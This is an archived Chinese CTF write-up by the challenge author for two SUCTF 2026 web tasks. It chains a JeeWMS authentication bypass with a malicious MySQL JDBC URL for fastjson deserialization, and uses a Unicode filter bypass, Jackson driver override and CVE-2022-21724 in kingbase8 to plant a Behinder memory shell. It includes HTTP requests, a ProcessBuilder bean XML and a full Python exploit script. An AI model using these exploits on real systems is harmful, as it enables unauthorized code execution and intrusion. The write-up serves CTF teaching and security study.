---
title: XCTF-SUCTF2026 JDBC-master&&wms
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2026/03/17/xctf-suctf2026-jdbc-masterwms
published_at: '2026-03-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 今年又一次参与了 suctf 的出题，和昨年最大的变化就是今年的 wp 怎么全是 ai 写的了/(ㄒoㄒ)/~…
license: 版权归原作者所有
content_hash: sha256:e61da7acb94623ea4296f1f338fab330efbaf3f301b8ee13c9a52a5464131a20
---

> **原文标题**：XCTF-SUCTF2026 JDBC-master&&wms
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2026/03/17/xctf-suctf2026-jdbc-masterwms>
> **发布日期**：2026-03-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

今年又一次参与了 suctf 的出题，和昨年最大的变化就是今年的 wp 怎么全是 ai 写的了/(ㄒoㄒ)/~~

Docker 环境：<https://github.com/team-su/SUCTF-2026/tree/main/web>

# SU_wms

jeewms存在非常老版本的mysql版本

![](./images/01.webp)

后台存在配置jdbc的模块

![](./images/02.webp)

该模块对传入的jdbc参数没有任何过滤，可以通过配置恶意mysql jdbc参数实现命令执行

![](./images/03.webp)

依赖中存在fastjson，可以利用mysql jdbc打fastjson反序列化实现命令执行

![](./images/04.webp)

利用java-chains配置恶意mysql 服务器

![](./images/05.webp)

但想要进后台必须要Cookie，在JeeWMS的鉴权这里存在一个判断，如果访问的URL里包含excludeContainUrls 就直接用return true放行 ：

![](./images/06.webp)

excludeContainUrls 的值包括下面两个：

![](./images/07.webp)

所以只要我们的url含这两个路径，访问的时候就无需鉴权直接放行，比如接口/jeewms/rest/cgformTemplateController.do ，正常访问的时候会被拦截：

![](./images/08.webp)

但是把URL换成 /jeewms/systemController/showOrDownByurl.do/../../rest/cgformTemplateController.do即可在未授权的情况下访问接口：

![](./images/09.webp)

结合鉴权绕过的漏洞，配合JDBC配置，即可实现在未授权情况下任意命令执行

此处的mysql jdbc url为

```
jdbc:mysql://127.0.0.1:3308/?detectCustomCollations=true&autoDeserialize=true&user=d163369
```

将user改为java-chains生成的user id，然后url 编码后替换参数url即可

```
POST /jeewms/systemController/showOrDownByurl.do/../../dynamicDataSourceController.do?testConnection HTTP/1.1
Host: xxxxxxx
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:148.0) Gecko/20100101 Firefox/148.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9,zh-TW;q=0.8,zh-HK;q=0.7,en-US;q=0.6,en;q=0.5
Accept-Encoding: gzip, deflate, br
Sec-GPC: 1
Connection: close
Cookie: JSESSIONID=6AD1142405C3298046DBDACF7FAC0317; JSESSIONID=A470B16BC3C1A63F71328DF4AF4120D5; java-chains-token-key=admin_token
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 258

id=&dbKey=aaa&description=aaa&dbType=mysql&driverClass=com.mysql.jdbc.Driver&url=jdbc%3Amysql%3A%2F%2Fxxx%2Exx%2Exxx%2Exxx%3A3308%2F%3FdetectCustomCollations%3Dtrue%26autoDeserialize%3Dtrue%26user%3Dd99cd32&autoDeserialize=true&dbName=a&dbUser=a&dbPassword=a
```

弹shell，拿flag

![](./images/10.webp)

# SU_JDBC-master

访问 127.0.0.1:8080 可以看到欢迎界面，证明环境成功搭建

![](./images/11.webp)

分析源码可以发现，`/api/connection` 接口有一个可以测试 jdbc 连接的功能：

![](./images/12.webp)

但直接测试接口会发现我们的请求被拦截了：

![](./images/13.webp)

回到源码，可以发现 `suctf` 这个接口被限制了不可访问：

![](./images/14.webp)

```
HttpServletRequest r = request;
HttpServletResponse res = response;
String servletPath = r.getServletPath();

if (servletPath != null && (
                servletPath.matches("(?i).*s\\W*u\\W*c\\W*t\\W*f.*")
                        || servletPath.toLowerCase().contains("suctf")
                        || servletPath.toLowerCase().replaceAll("[^a-z0-9]", "").contains("suctf")
        )) {
            res.setStatus(HttpServletResponse.SC_FORBIDDEN);
            res.getWriter().write("blocked by filter");
            return false;
        }
```

可以看到这里的限制逻辑是获取 `getServletPath`，先用大小写不敏感的正则表达式过滤 `suctf`，然后把 `ServletPath` 转小写之后和 `suctf`对比，确保访问的 url 不含这几个关键字。分析 WebConfig 可以发现路由匹配这里被设置了大小写不敏感：

![](./images/15.webp)

当 Spring 底层被设置大小写不敏感之后，路由匹配走的逻辑是 `this.rawPattern.equalsIgnoreCase(str)` ：

![](./images/16.webp)

`equalsIgnoreCase` 的匹配逻辑是逐字符利用 `regionMatches`做匹配：

![](./images/17.webp)

这里有一个很有趣的点，java 官方也意识到某些特殊字符在大小写的转换上会有差异，所以这里的选择是：**在字符匹配上，不要求同时满足两个字符大写和小写均相同，而是只要大写或者小写相同即可满足匹配**：

![](./images/18.webp)

在 java 里存在一些特殊的 unicode 字符，大小写转换的时候会出现差异，比如字符”ı”转大写之后会变成”I”，字符”ſ”转换大写之后会变成”S”

```
package JDBC;

public class upper {
    public static void main(String[] args) {
        String var1 = "ı";
        String var2 = "ſ";
        System.out.println(var1.toUpperCase().equals("I"));
        System.out.println(var2.toUpperCase().equals("S"));
    }
}
```

![](./images/19.webp)

这里我们就能明白，其实之前转小写的检查在这里是无效的，因为我们的特殊字符”ſ”转换大写之后会变成”S”通过路由匹配逻辑，而转小写的时候它和”s”无关，所以能够绕过检测。

但还有一个问题就是这里还有一个大小写不敏感的正则匹配逻辑，我们的特殊 unicode 字符能绕过它吗？其实是可以的，我们看到 java 里正则匹配的底层逻辑，只有在带 UNICODE_CASE（例如 (?u)）时，才会用 Character，此时走的是标准的 `Character.toLowerCase/toUpperCase`：

![](./images/20.webp)

而我们这里写的匹配里没有这个，所以默认走的是 ascii 模式，它的实现其实是“只动 A–Z”，其它原样返回，由于我们的特殊字符根本就不在标准字母之内，直接就被跳过了，所以也能绕过该大小写不敏感的匹配：

![](./images/21.webp)

所以现在我们就明白，绕过匹配的核心就是用 `ſuctf`代替 `suctf`，在最终路由匹配的时候`ſuctf`会被转大写，成功匹配上`suctf`，在发请求的时候需要编一下码：

```
POST /api/connection/%C5%BFuctf HTTP/1.1
Host: 127.0.0.1:8080
Content-Length: 120
sec-ch-ua: "Not(A:Brand";v="24", "Chromium";v="122"
sec-ch-ua-platform: "Windows"
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.57 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://127.0.0.1:8080
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1:8080/api/connection
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: close

{"urlType":"jdbcUrl","jdbcUrl":"jdbc:postgresql://127.0.0.1:5432/test","username":"postgres","password":"your_password"}
```

![](./images/22.webp)

这其实是一个很有趣的点，对于大小写不敏感这个操作，其实许多开发者根本不知道底层具体是怎么实现的，可能是通过转大写，也可能是先转一次小写再转一次大写，这就导致某些情况，比如题目里这样，开发者自以为写了一个很安全的检查，先转小写再用正则，但其实底层可以通过转大写的方式进行绕过

现在进入第二关，由于是postgresql，想必许多师傅已经情不自禁的开始尝试 CVE-2022-21724 了，但要注意，我这里给的 postgresql 驱动可是42.3.6的版本，早就过了漏洞的影响版本了，你当然是打不通的（事实上 dataease 的 postgresql 也是这个版本，所以根本没法利用 postgresql，我很好奇之前的人是怎么水到 dataease postgresql 绕过的 cve 的）

![](./images/23.webp)

虽然我在我博客上分享过高版本 postgresql jdbc RCE 的办法：[postgresql jdbc鸡肋RCE](https://fushuling.com/index.php/2026/01/27/postgresql-jdbc鸡肋rce/)，但这个东西利用限制还是比较高的，感觉实战能利用的概率很低，在我的预期设计里本题也不是用这个点

认真复现过CVE-2022-21724的师傅应该知道，CVE-2022-21724出现的根本原因是驱动程序在实例化类之前没有验证类是否实现了预期的接口，所以导致攻击者可以利用一些恶意的类来实现rce，我们看到官方的[补丁](https://github.com/pgjdbc/pgjdbc/commit/f4d0ed69c0b3aae8531d83d6af4c57f22312c813)，可以看到他们修复的逻辑就是添加了代码逻辑验证该类是否实现了预期的接口，而不是直接实例化传入的类名：

![](./images/24.webp)

我们这个项目里的postgresql便是如此，可以看到这里多了`SocketFactory.class`：

![](./images/25.webp)

难道出题人是让我们绕postgresql的补丁吗，出题人也太坏了！！！

![](./images/26.webp)

当然不是，要是真能绕我肯定早就拿去交了咋可能拿来出题，在drivers那里，除了postgresql-42.3.6.jar还有一个kingbase8-8.6.jar，虽然你在网上搜不到什么现成能打的nday，但能发现它是一个基于postgresql的国产引擎：

![](./images/27.webp)

我们同样看到它的`SocketFactoryFactory`的部分，可以看到它的这一部分基本上和postgresql一样，并且是没有`SocketFactory.class`的未修复版本，所以**我们仍然可以利用CVE-2022-21724**(我遇到过好几个项目都是 postgresql 没洞但是kingbase8有洞，可能是信创害的)：

![](./images/28.webp)

现在还有一个问题，这个项目的默认jdbc逻辑是走postgresql的，不走kingbase8，我们该怎么实现连接呢？回到一开始，这个项目的jdbc连接由两部分组成，一是通过`configuration.getJdbc()`获取对应的jdbc url，二是通过`configuration.getDriver()`获取对应的驱动，`configuration.getJdbc()`这里还好，因为没有做校验，所以我们写`jdbc:kingbase8:`想必也能通过验证，但驱动这一块怎么办呢，`configuration.getDriver()`可直接返回的是`org.postgresql.Driver`：

![](./images/29.webp)

这里有一个比较不容易注意到的地方，我们传入的`configurationJson`是通过 `objectMapper.readValue`实例化对应的`Pg.class`的，而`objectMapper`来自于`com.fasterxml.jackson.databind.ObjectMapper`，所以这里走的其实是jackson的反序列化：

![](./images/30.webp)

这里有一个非常有趣的点，Jackson（以及其他大多数 JSON 反序列化框架）的工作方式是：

- 先创建对象实例（会执行默认值初始化）。
- 再根据 JSON 中的字段进行赋值。
- 如果 JSON 中有某个字段，它会覆盖对象的默认值。
- 如果 JSON 中没有某个字段，则对象的该字段会保留默认值。

也就是说：**我们其实可以主动指定 driver 的值来覆盖默认的 driver 的值 org.postgresql.Driver**

这里我们本地可以做个小实验：

```
package JDBC;

import com.fasterxml.jackson.core.JsonProcessingException;
import com.fasterxml.jackson.databind.ObjectMapper;

public class parse {
    private static final ObjectMapper objectMapper;

    static {
        objectMapper = new ObjectMapper();
    }

    public static <T> T parseObject(String json, Class<T> classOfT) {
        if (json == null) return null;
        T t = null;
        try {
            t = objectMapper.readValue(json, classOfT);
        } catch (JsonProcessingException e) {
            e.printStackTrace();
        }
        return t;
    }

    public static void main(String[] args) {
        H2 h2 = parseObject("{\"driver\":\"org.h2.Driver\"}",H2.class);
        System.out.println(h2.getDriver());
    }
}

class H2 {
    private String driver = "oracle.jdbc.driver.OracleDriver";
    public String getDriver() {
        return driver;
    }
}
```

![](./images/31.webp)

可以看到，我们主动传入 `org.h2.Driver` 成功覆盖了默认的 `oracle.jdbc.driver.OracleDriver`。因此现在的思路就比较明显了，我们只需要传入kingbase8对应的jdbc url，再指定driver的值为 `com.kingbase8.Driver`，那么返回的就会是kingbase8的jdbc url，指定的jdbc引擎也会是kingbase8对应的引擎，按照kingbase8的逻辑实现jdbc连接。（PS：我通过 json 属性覆盖巧妙绕过了所有 JDBC 检测拿到了CVE-2025-57772，详情可以看 [转化思路：如何巧妙绕过 DataEase 所有 jdbc 检测](https://fushuling.com/index.php/2025/08/11/the-end-of-dataease-jdbc-bypass/)）

但是当我们兴冲冲的想直接利用 `CVE-2022-21724`的时候可以发现还是不行，怎么还有奇怪的黑名单：

![](./images/32.webp)

![](./images/33.webp)

常见的参数全被 ban 了，而无论是 kingbase8 还是 postgresql，在键的解析上都没有什么特性，必须精确匹配，虽然在值上走了一次解码，但放在我们这个场景也没什么用，主要是参数被 ban 了。

再看到 kingbase8 的源码，首先 `:/`的绕过比较简单，无论是 postgresql 还是 kingbase8 都有一个特性，就是可以忽略 `ip` 和 `/`，如果没有 ip 和 port，驱动会补一个默认的，所以 url 可以这么写：

```
jdbc:kingbase8:?a=1
```

![](./images/34.webp)

接着往下分析有一个很有意思的点，就是kingbase8 其实可以通过配置文件来进行属性实例化：

![](./images/35.webp)

具体而言，这个参数是 `ConfigurePath`，所以一个自然而然的思路就是通过这个配置文件来利用 CVE-2022-21724，在配置文件里设置 `socketFactory` 和 `socketFactoryArg`

![](./images/36.webp)

我们本地可以尝试一下，先写一个配置文件 evil.txt：

```
socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext
socketFactoryArg=http://127.0.0.1:50025/exp.xml
```

然后写一个 exp.xml，然后用 python -m http.server 50025 启动web 服务

```
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans
       http://www.springframework.org/schema/beans/spring-beans.xsd">

    <bean id="calc" class="java.lang.ProcessBuilder" init-method="start">
        <constructor-arg>
            <list>
                <value>cmd</value>
                <value>/c</value>
                <value>calc</value>
            </list>
        </constructor-arg>
    </bean>

</beans>
```

```
package JDBC;

import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.SQLException;

public class kingbaseRCE {
    public static void main(String[] args) throws SQLException {
        String url ="jdbc:kingbase8:?ConfigurePath=/D:/test/evil.txt";
        Connection conn = DriverManager.getConnection(url, "", "");
    }
}
```

![](./images/37.webp)

看起来我们离成功很近了，实则还有很远，首先这个配置文件不能用远程地址，只能是本地路径，其次题目是不出网的

提到 jdbc 且需要临时文件，大家能想起来的应该是 m4x 哥哥的一篇文章：[从JDBC MySQL不出网攻击到spring临时文件利用](https://xz.aliyun.com/news/17830)，这里给出的思路是用 spring 的临时文件配合 linux fd 进行利用，以及p神的 postgresql 不出网挑战：[ClassPathXmlApplicationContext的不出网利用](https://www.leavesongs.com/PENETRATION/springboot-xml-beans-exploit-without-network.html)

想要成功完成不出网利用需要同时利用上面两篇文章，也需要两次临时文件，首先 kingbase8 的配置文件就需要一个临时文件，其次，利用 `CVE-2022-21724`也需要临时文件，因为必须通过 xml 不出网的触发 rce。单纯的利用 fd 是不可能完成的，因为如果配置文件里指向 xml 的临时文件也用的 fd，爆破空间也太大了，爆配置文件需要 fd，爆配置文件里指向 xml 的地址也需要 fd，太难实现了

但当我们看到p神的博客，可以发现其实 `socketFactoryArg`指向的地址是可以用通配符的，所以配置文件里指向 xml 的地址其实可以精确指定到临时文件那个目录，根本不需要爆破：

![](./images/38.webp)

现在的思路就很明显了，需要两次临时文件，第一个临时文件是kingbase8的配置文件，第二个临时文件是触发RCE所需的xml，第一个临时文件用 fd 爆破，然后在配置文件里通过通配符指向 xml 对应的临时文件，这样即可通过一次爆破实现利用

但当我们兴冲冲的这么利用的时候，会发现一个很奇怪的报错：

![](./images/39.webp)

这是因为当我们在 `socketFactoryArg`利用通配符指向某个目录时，它会默认对该目录的所有文件都按照 xml 进行解析，只要有一个文件不符合 xml 格式就会报错，而我们的那个配置文件不符合 xml 格式，所以报错了。

我们再回到 kingbase8 解析配置文件的逻辑，这里用的是 JDK 自带的 `Properties.load(InputStream)`，需要的是标准的 Java Properties 文件格式，也就是纯文本的 key=value 形式，一行一条属性：

![](./images/40.webp)

而标准的 Java Properties 文件格式其实是一个非常宽松的格式，每一行里如果出现不符合格式键值对的格式会被跳过，只去解析符合格式的属性，所以我们其实可以将配置文件做一定的变形，让它即满足标准的 xml 格式，又满足 Java Properties 格式：

```
<?xml version="1.0" encoding="UTF-8"?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">

    <bean id="poc" class="java.lang.String">
        <constructor-arg value="
socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext
socketFactoryArg=file:/${catalina.home}/**/*.tmp
        " />
    </bean>
</beans>
```

为了满足临时文件所需要的大体积，我们需要填充一些字符，这里我们需要在不影响 xml 格式的情况下引入，这里就用换行符即可，恶意xml这里由于是不出网，所以还需要打内存马，这里我们就使用 java-chain 来生成冰蝎马

![](./images/41.webp)

```
密码: LtgpWibaIA
请求路径: /*
请求头: Accept: yzhmcyzYChVRpdcX
脚本类型: JSP
```

![](./images/42.webp)

完整脚本如下：

```
import socket
import threading
import time
import requests
import json
from concurrent.futures import ThreadPoolExecutor, as_completed

HOST = "1.95.113.59"
PORT = 10020
URL = HOST + ":" + str(PORT)

import socket
import time

def cache_tmp(fileName):
    filepath = fileName
    with open(filepath, "rb") as f:
        raw_data = f.read().strip()
    data_hex = raw_data.hex()
    a = data_hex
    a = (
        b"""POST /api/connection HTTP/1.1
Host: """
        + URL.encode()
        + b"""
Accept-Encoding: gzip, deflate
Accept: */*
Content-Type: multipart/form-data; boundary=xxxxxx
User-Agent: python-requests/2.32.3
Content-Length: 1296800

--xxxxxx
Content-Disposition: form-data; name="file"; filename="a.txt"

{{payload}}
""".replace(
            b"\n", b"\r\n"
        ).replace(
            b"{{payload}}", bytes.fromhex(a) + b"\n" * 1024 * 124
        )
    )
    s = socket.socket()
    s.connect((HOST, PORT))
    s.sendall(a)
    time.sleep(1111111)

def exp():
    url = f"http://{HOST}:{PORT}/api/connection/%C5%BFuctf"
    headers = {
        "Host": URL,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:145.0) Gecko/20100101 Firefox/145.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2",
        "Content-Type": "application/json",
    }

    def send_request(fd):
        print(f"当前爆破到fd: {fd}")
        named_pipe_path = f"/proc/self/fd/{fd}"
        payload = {
            "urlType": "jdbcUrl",
            "driver": "com.kingbase8.Driver",
            "jdbcUrl": f"jdbc:kingbase8:?ConfigurePath={named_pipe_path}",
            "username": "postgres",
            "password": "your_password",
        }
        payload_json = json.dumps(payload).encode("utf-8")
        headers["Content-Length"] = str(len(payload_json))
        try:
            print(f"[exp] POST with fd={fd}")
            with requests.Session() as sess:
                r = sess.post(url, headers=headers, data=payload_json, timeout=5)
            print(r.text)
            time.sleep(2)
            return f"[exp] fd={fd} -> {r.status_code} len={len(r.content or b'')}"
        except Exception as e:
            return f"[exp] fd={fd} -> exception: {e}"

    with ThreadPoolExecutor(max_workers=10) as executor:
        futures = {executor.submit(send_request, fd): fd for fd in range(21, 50)}
        for future in as_completed(futures):
            print(future.result())

t1 = threading.Thread(target=cache_tmp, args=("./evil.txt",))
t1.start()
time.sleep(1)
t2 = threading.Thread(target=cache_tmp, args=("./exp.xml",))
t2.start()
time.sleep(1)
exp()
```

我自己的脚本还是蛮稳定的，并发爆破能很快触发内存马加载最后连接冰蝎

![](./images/43.webp)

PS：上面的每一步真的都是由实战改编出来的，恭喜做出来这道题的师傅，你们已经是 JDBC 大师了！
